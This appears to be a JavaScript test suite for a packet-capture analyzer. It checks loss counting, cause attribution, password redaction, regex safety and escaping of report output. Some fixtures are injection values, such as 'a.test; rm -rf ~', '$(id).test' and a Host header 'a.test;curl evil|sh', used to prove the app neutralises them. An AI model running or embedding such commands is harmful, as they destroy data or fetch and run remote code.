// node tests/trust.js
// What the app says must not go further than what the packets show: copies are not loss, a coincidence is not a cause, a command has nothing that came from the wire,
// a password does not leave by another door, and half a capture does not get a clean bill.
const fs = require('fs');
const path = require('path');
const { I18N, Engine, part, read, PARTS } = require('./load.js');
const { B, b64, talk, cap, line } = require('./content-case.js');
let bad = 0;
let n = 0;
const ok = (c, m) => {
  n++;
  if (!c) {
    bad++;
    console.error('FAIL', m);
  }
};
const eq = (a, b, m) =>
  ok(JSON.stringify(a) === JSON.stringify(b), m + ': ' + JSON.stringify(a) + ' instead of ' + JSON.stringify(b));
const open = async (b) => Engine.analyze(await Engine.decode(b));
const S = (f) => fs.readFileSync(path.join(__dirname, '..', 'src', f), 'utf8');
const Pdf = part('pdf.js', 'Pdf');
const Report = part('report.js', 'Report', { I18N, Engine, Pdf });
const all = (...L) => open(cap(L.flat().sort((p, q) => p.t - q.t)));
const get = (u, h = 'app.test') => `GET ${u} HTTP/1.1\r\nHost: ${h}\r\n\r\n`;
const ans = (s = '200 OK', b = 'ok') => `HTTP/1.1 ${s}\r\nContent-Length: ${b.length}\r\n\r\n${b}`;
const sig = (r) => r.D.map((d) => d.sig);
const has = (r, s) => r.D.find((d) => d.sig === s);
const big = 'x'.repeat(1400);

(async () => {
  // 1. copies made by the capture, and data that was really sent again
  for (const [m, a, b, id] of [
    ['IPv4', '10.0.0.5', '93.184.216.34'],
    ['IPv4 with no IP ID', '10.0.0.5', '93.184.216.34', 0],
    ['IPv6', '2001:db8:0:0:0:0:0:5', '2001:db8:1:0:0:0:0:9'],
  ]) {
    const c = line(a, b, 80, 0, { id });
    const step = (w, fl, d) => {
      c.put(w, fl, d);
      c.copy();
      c.t += 0.01;
    };
    step(0, 2);
    step(1, 18);
    step(0, 16);
    step(0, 24, get('/a'));
    for (let i = 0; i < 40; i++) {
      step(1, 24, big);
      step(0, 16);
    }
    step(0, 17);
    step(1, 17);
    step(0, 16);
    let r = await all(c.out);
    eq(
      [sig(r), r.stats.retxSeg, r.caps.map((x) => x.sig)],
      [[], 0, ['cap-dup']],
      m + ': each packet twice is not loss',
    );
    eq(r.C[0].s[1].bytes, 40 * 1400, m + ': and does not double the volume');
    const e = line(a, b, 80, 0, { id }).open();
    e.put(0, 24, get('/a'));
    for (let i = 0; i < 60; i++) {
      e.t += 0.02;
      const s = e.q[1];
      e.put(1, 24, big);
      if (i % 6 === 5) {
        e.t += 0.25;
        e.put(1, 24, big, s);
      }
      e.t += 0.01;
      e.put(0, 16);
    }
    r = await all(e.out);
    const d = has(r, 'tcp-loss');
    ok(
      d && d.p.re === 10 && d.p.rto === 10 && !r.caps.some((x) => x.sig === 'cap-dup'),
      m + ': sent again after the timer is counted: ' + JSON.stringify(d && d.p.re),
    );
    eq(r.C[0].s[1].bytes, 60 * 1400, m + ': each byte once');
    // fast retransmission in a LAN: 1 ms later, because the other side asked for it
    const f = line(a, b, 80, 0, { id }).open();
    f.put(0, 24, get('/a'));
    for (let i = 0; i < 40; i++) {
      f.t += 0.02;
      const s = f.q[1];
      f.put(1, 24, big);
      if (i % 8 === 7) {
        for (let k = 0; k < 3; k++) {
          f.t += 0.0002;
          f.put(1, 24, big);
        }
        for (let k = 0; k < 4; k++) {
          f.t += 0.0002;
          f.put(0, 16, '', undefined, s);
        }
        f.t += 0.0002;
        f.put(1, 24, big, s);
      }
      f.t += 0.002;
      f.put(0, 16);
    }
    r = await all(f.out);
    eq(r.stats.retxSeg, 5, m + ': a fast retransmission is still seen');
  }
  // 2. the volume that left: what was sent again does not make an upload bigger, and what the capture missed the first time counts once
  {
    const up = async (times) => {
      const c = line('10.0.0.5', '93.184.216.34', 443, 0).open();
      for (let i = 0; i < 5000; i++) {
        const s = c.q[0];
        c.put(0, 24, big);
        for (let k = 1; k < times; k++) {
          c.t += 0.3;
          c.put(0, 24, big, s);
        }
        c.t += 0.001;
        if (i % 4 === 3) c.put(1, 16);
      }
      return all(c.close().out);
    };
    const one = await up(1);
    const two = await up(2);
    eq([one.C[0].s[0].bytes, two.C[0].s[0].bytes], [7e6, 7e6], '7 MB, sent once or twice');
    ok(!has(one, 'exfil') && !has(two, 'exfil'), 'and neither passes the limit of 10 MB');
  }
  {
    const c = line('10.0.0.5', '93.184.216.34', 80, 0).open();
    c.put(0, 24, get('/a'));
    c.t += 0.01;
    const s = c.q[1];
    c.q[1] += 1400;
    c.put(1, 24, big);
    c.t += 0.3;
    c.put(1, 24, big, s);
    c.t += 0.01;
    c.put(1, 24, big, s);
    c.t += 0.01;
    const r = await all(c.close().out);
    eq(r.C[0].s[1].bytes, 2800, 'a piece that shows only the second time');
  }
  // 3. the wait and what explains it are compared in the same conversation
  {
    const late = (c, rto, think) => {
      const s = c.q[0];
      c.put(0, 24, get('/r'));
      if (rto) {
        c.t += rto;
        c.put(0, 24, get('/r'), s);
      }
      c.t += think;
      c.put(1, 24, ans());
      c.t += 0.01;
      c.put(0, 16);
    };
    const L = [];
    for (let i = 0; i < 12; i++) {
      const c = line('10.0.1.' + i, '10.0.9.9', 80, i, { to: L }).open();
      for (let k = 0; k < 3; k++) late(c, 0.4, 0.01);
      c.close();
    }
    const M = [...L];
    {
      const c = line('10.0.1.50', '10.0.9.9', 80, 40, { to: M }).open();
      late(c, 0, 6);
      c.close();
    }
    let r = await all(M);
    let h = r.rca.hypotheses.list.find((x) => r.D[x.b].sig === 'app-slow');
    ok(
      !h || (h.st !== 'supported' && h.dn.some((v) => v[0] === 'hy.rton')),
      '14 s of stops in other conversations do not explain a wait of 6 s: ' + JSON.stringify(h && [h.st, h.dn]),
    );
    const N = [...L];
    for (let j = 0; j < 2; j++) {
      const c = line('10.0.1.5' + j, '10.0.9.9', 80, 40 + j * 9, { to: N }).open();
      late(c, 3, 0.5);
      late(c, 3, 0.2);
      late(c, 3, 0.2);
      c.close();
    }
    r = await all(N);
    h = r.rca.hypotheses.list.find((x) => r.D[x.b].sig === 'app-slow');
    ok(
      h && h.a !== null && h.up.some((v) => v[0] === 'hy.rto' && v[1].a > 2.9 && v[1].b < 3.6),
      'a stop of 3 s inside a wait of 3.5 s does: ' + JSON.stringify(h && h.up),
    );
  }
  // 4. a refusal that happens all the time is not the cause of the errors of another request
  {
    const make = (apart) => {
      const L = [];
      for (let i = 0; i < 120; i++) {
        const err = apart ? i % 30 === 0 : i >= 60 && i < 80;
        const c = line('10.0.1.' + (20 + (i % 30)), '10.0.0.20', 80, i * 2 + 0.4, { to: L }).open();
        c.put(0, 24, get(err ? '/bad' : '/ok'));
        c.t += 0.02;
        c.put(1, 24, ans(err ? '500 Internal Server Error' : '200 OK'));
        c.close();
        if (apart ? i % 5 === 0 : err) {
          const x = line('10.0.0.20', '10.0.0.99', 5432, apart ? i * 2 : i * 2 + 0.435, { to: L });
          x.put(0, 2);
          x.t += 0.001;
          x.put(1, 20);
        }
      }
      return all(L);
    };
    let r = await make(true);
    const link = (r) => r.rca.links.some((l) => r.D[l.a].sig === 'tcp-refused' && r.D[l.b].sig === 'http-500');
    ok(has(r, 'http-500') && has(r, 'tcp-refused') && !link(r), 'no link between things that never meet');
    const h = r.rca.hypotheses.list.find((x) => r.D[x.b].sig === 'http-500');
    eq(
      [h && h.a, h && h.alt.map((a) => a.st + ' ' + a.why[0])],
      [null, ['contradicted ry.apart']],
      'and the reason is told',
    );
    for (const l of ['en', 'pt', 'es']) {
      I18N.lang = l;
      ok(!/ry\.|undefined|NaN|\{\w/.test(Report.causes(r, I18N.ms)), 'reason in ' + l);
    }
    I18N.lang = 'en';
    r = await make(false);
    ok(link(r), 'the same refusal during the errors is linked');
  }
  // 5. one rule for what is an inside address
  eq(
    [
      '10.1.1.1',
      '100.64.0.1',
      '100.127.9.9',
      '100.128.0.1',
      '172.31.0.1',
      '172.32.0.1',
      'fe80::1',
      'fd00::1',
      '::1',
      '2001:db8::1',
    ].map((x) => Engine.isPriv(x)),
    [true, true, true, false, true, false, true, true, true, false],
    'inside',
  );
  const more = PARTS.engine.filter((f) => /192\\\.168/.test(read(f)));
  eq(more, ['intel.js'], 'and nowhere else in the engine');
  {
    const c = line('100.64.0.5', '93.184.216.34', 443, 0).open();
    for (let i = 0; i < 8000; i++) {
      c.put(0, 24, big);
      c.t += 0.001;
    }
    c.put(1, 16);
    ok(
      has(await all(c.close().out), 'exfil'),
      'an upload from a carrier or VPN address (100.64.0.0/10) counts as leaving',
    );
  }
  // 6. a command to copy has only names, addresses and numbers
  {
    const nasty = [
      'a.test; rm -rf ~',
      '$(id).test',
      'a`id`.test',
      '--config=x',
      'a|b',
      'a&b',
      "a'b",
      'a"b',
      'a b',
      'a\nb',
      '<img src=x>',
      '-x',
    ];
    for (const v of nasty) {
      for (const t of ['`dig {name}`', 'Run `curl -v {name}` now', '`x {a?{name}:y}`']) {
        const o = I18N.fmt(t, { name: v, a: 1 });
        ok(o.includes('NAME') && !o.includes(v), 'in ' + t + ': ' + o);
        ok(!I18N.fmt(t, { name: v, a: 1 }, true).includes(I18N.esc(v)), 'in HTML');
      }
    }
    for (const v of ['www.example.com', '10.0.0.1', '2001:db8::1', '/share/x-1', 'db_01:5432']) {
      eq(I18N.fmt('`dig {name}`', { name: v }), '`dig ' + v + '`', 'a normal value stays');
    }
    const o = I18N.fmt('Look for {name}.', { name: 'x` rm -rf ~ `y' });
    eq(o.split('`').length, 1, 'a value cannot open a command: ' + o);
    const r = await open(
      cap(
        Array.from({ length: 4 }, (_, i) =>
          talk(80, [
            [0, get('/', 'a.test;curl evil|sh')],
            [1, ans('503 Service Unavailable')],
          ]),
        ).flat(),
      ),
    );
    for (const l of ['en', 'pt', 'es']) {
      I18N.lang = l;
      for (const d of r.D) {
        for (const s of Engine.txt(d).x) {
          for (const c of s.split('`').filter((_, i) => i % 2)) {
            ok(!/[;|&$<>]\s*curl|evil/.test(c), d.sig + ' in ' + l + ': ' + c);
          }
        }
      }
    }
    I18N.lang = 'en';
  }
  // 7. the login of a proxy or of an address
  {
    const P = 'S3cret-Prx';
    const H = `Proxy-Authorization: Basic ${b64('ana:' + P)}\r\n`;
    const r = await open(
      cap(
        Array.from({ length: 6 }, () => [
          ...talk(
            8080,
            [
              [0, `CONNECT ana:${P}@bank.example:443 HTTP/1.1\r\nHost: ana:${P}@bank.example:443\r\n${H}\r\n`],
              [
                1,
                'HTTP/1.1 407 Proxy Authentication Required\r\nProxy-Authenticate: Basic realm="p"\r\nContent-Length: 0\r\n\r\n',
              ],
            ],
            { s: '10.0.0.80' },
          ),
          ...talk(
            80,
            [
              [
                0,
                `GET http://ana:${P}@intranet.example/x?token=${P} HTTP/1.1\r\nHost: ana:${P}@intranet.example\r\n\r\n`,
              ],
              [1, ans('500 Internal Server Error')],
            ],
            { s: '10.0.0.80' },
          ),
        ]).flat(),
      ),
    );
    const out = [
      Report.captureJson(r, { files: [] }),
      Report.md(Report.capture(r, { name: 'x' })),
      JSON.stringify(r.D.map((d) => [d.p, Engine.txt(d)])),
      JSON.stringify(r.C.map((c) => [c.nm, c.url, c.req])),
      r.P.map((p) => Engine.info(p)).join('\n'),
      JSON.stringify(r.hosts.list.map((h) => h.nm)),
    ];
    ok(r.D.length > 0, 'there are findings');
    out.forEach((t, i) => ok(!t.includes(P), 'the password left by door ' + i));
    ok(/\*\*\*@/.test(out[3] + out[4]), 'and the address says that there was one');
  }
  // 8. nothing found is not the same as nothing wrong
  {
    const say = async (L) => Report.none(await all(L));
    const full = [];
    const half = [];
    for (let i = 0; i < 20; i++) {
      const c = line('10.0.0.5', '93.184.216.34', 80, i, { to: full }).open();
      c.put(0, 24, get('/' + i));
      c.t += 0.02;
      c.put(1, 24, ans());
      c.close();
    }
    half.push(...full.filter((p) => p.d.readUInt16BE(36) === 80));
    const a = await say(full);
    const b = await say(half);
    eq(a, 'No problem found in this capture.', 'a whole capture');
    ok(a !== b && /in the part that this capture shows/.test(b) && /direction/.test(b), 'one side only: ' + b);
  }
  // 9. a rule from somebody else ends in time, and gives the same answer as the browser
  {
    const T = (re, s) => {
      const o = Engine.readRules(JSON.stringify([{ name: 'x', when: { field: 'dns', op: 'matches', value: re } }]));
      return o.bad.length ? o.bad[0].err[0] : o.rules[0].test({ tx: [{ q: s }] }, null, 0);
    };
    let z = 11;
    let d = 0;
    const rnd = (k) => {
      z = (z * 1103515245 + 12345) & 0x7fffffff;
      return (z >> 8) % k;
    };
    for (const re of [
      '^(ab)+$',
      '(a|b|1)+-',
      '^(?:a.)*b',
      'a{2,3}b|^1',
      '(a+)+$',
      '^(a|ab)(b|1)*$',
      '[a-b]+[^a]+$',
      '\\b(a1)*\\b',
      '(\\w+\\.)+\\w+$',
      '(a?){3}b{1,}',
      'a{,3}',
      '(x)?^a',
      '.*.*a.*b',
      '(\\d|\\-){2}',
      '[\\]a]+(b|\\.)*$',
      '(^a|b$)+',
      '(?<n>a)+?b',
      '(|a)+b',
      '\\x61+(\\.|\\u0062)+',
    ]) {
      for (let k = 0; k < 200; k++) {
        let s = '';
        for (let j = 1 + rnd(9); j-- > 0;) s += 'ab1-._ B'[rnd(8)];
        if (new RegExp(re, 'i').test(s) !== T(re, s)) {
          d++;
          if (d < 4) ok(false, re + ' on ' + JSON.stringify(s));
        }
      }
    }
    eq(d, 0, 'the same answers');
    for (const re of ['^([a-z0-9]+)+$', '(a|a)+$', '.*.*.*.*x', '(a?){25}a{25}$', '^(\\w+\\s?)*$']) {
      const t = Date.now();
      T(re, 'a'.repeat(2000) + '!');
      ok(Date.now() - t < 400, re + ' took ' + (Date.now() - t) + ' ms');
    }
    for (const re of ['(?=a)b', '(a)\\1', '(a{1,1000}){1,1000}', '(', '[']) {
      eq(T(re, 'a'), 'ru.e.re', re + ' is refused');
    }
  }
  // 10. text of a capture inside Markdown stays text
  {
    const M = Report.mdText;
    eq(
      [
        M('![x](http://t.test/p.png)'),
        M('<img src=x>'),
        M('# a\n# b'),
        M('1. a'),
        M('- a'),
        M('a|b'),
        M('_ldap._tcp.x_y'),
      ],
      [
        '!\\[x\\](http://t.test/p.png)',
        '\\<img src=x\\>',
        '\\# a # b',
        '1\\. a',
        '\\- a',
        'a\\|b',
        '\\_ldap.\\_tcp.x_y',
      ],
      'escaped',
    );
    eq(
      [M('see `tcpdump -i any` *x*', 1), M('see `x`')],
      ['see `tcpdump -i any` \\*x\\*', 'see \\`x\\`'],
      'commands of the app',
    );
    eq([Report.mdCode('a`b'), Report.mdCode('ip')], ['`` a`b ``', '`ip`'], 'code');
    const r = await open(
      cap(
        Array.from({ length: 4 }, () =>
          talk(80, [
            [0, get('/![x](http://evil.test/p.png)<b>|', 'a.test')],
            [1, ans('503 Service Unavailable')],
          ]),
        ).flat(),
      ),
    );
    const t = Report.md(Report.capture(r, { name: 'a](b).pcap' }));
    ok(r.D.length && !/(?<!\\)\]\(/.test(t) && !/(?<!\\)<b/.test(t), 'the whole report');
  }
  // 11. texts that said more than the packets show
  for (const l of ['en', 'pt', 'es']) {
    const c = S('catalog/' + l + '.txt');
    const x = c
      .split('\n')
      .find((s) => s.startsWith('tcp-timeout|'))
      .split('|')[6]
      .split(';;');
    eq(x.length, 4, l + ': the way in, the way back, or the server');
    ok(!/not at fault|não tem culpa|no tiene la culpa/.test(c), l + ': nobody is cleared');
  }
  console.log(bad ? `${n - bad} of ${n} checks passed` : `${n} checks of what the app may say: all good`);
  process.exit(bad ? 1 : 0);
})();
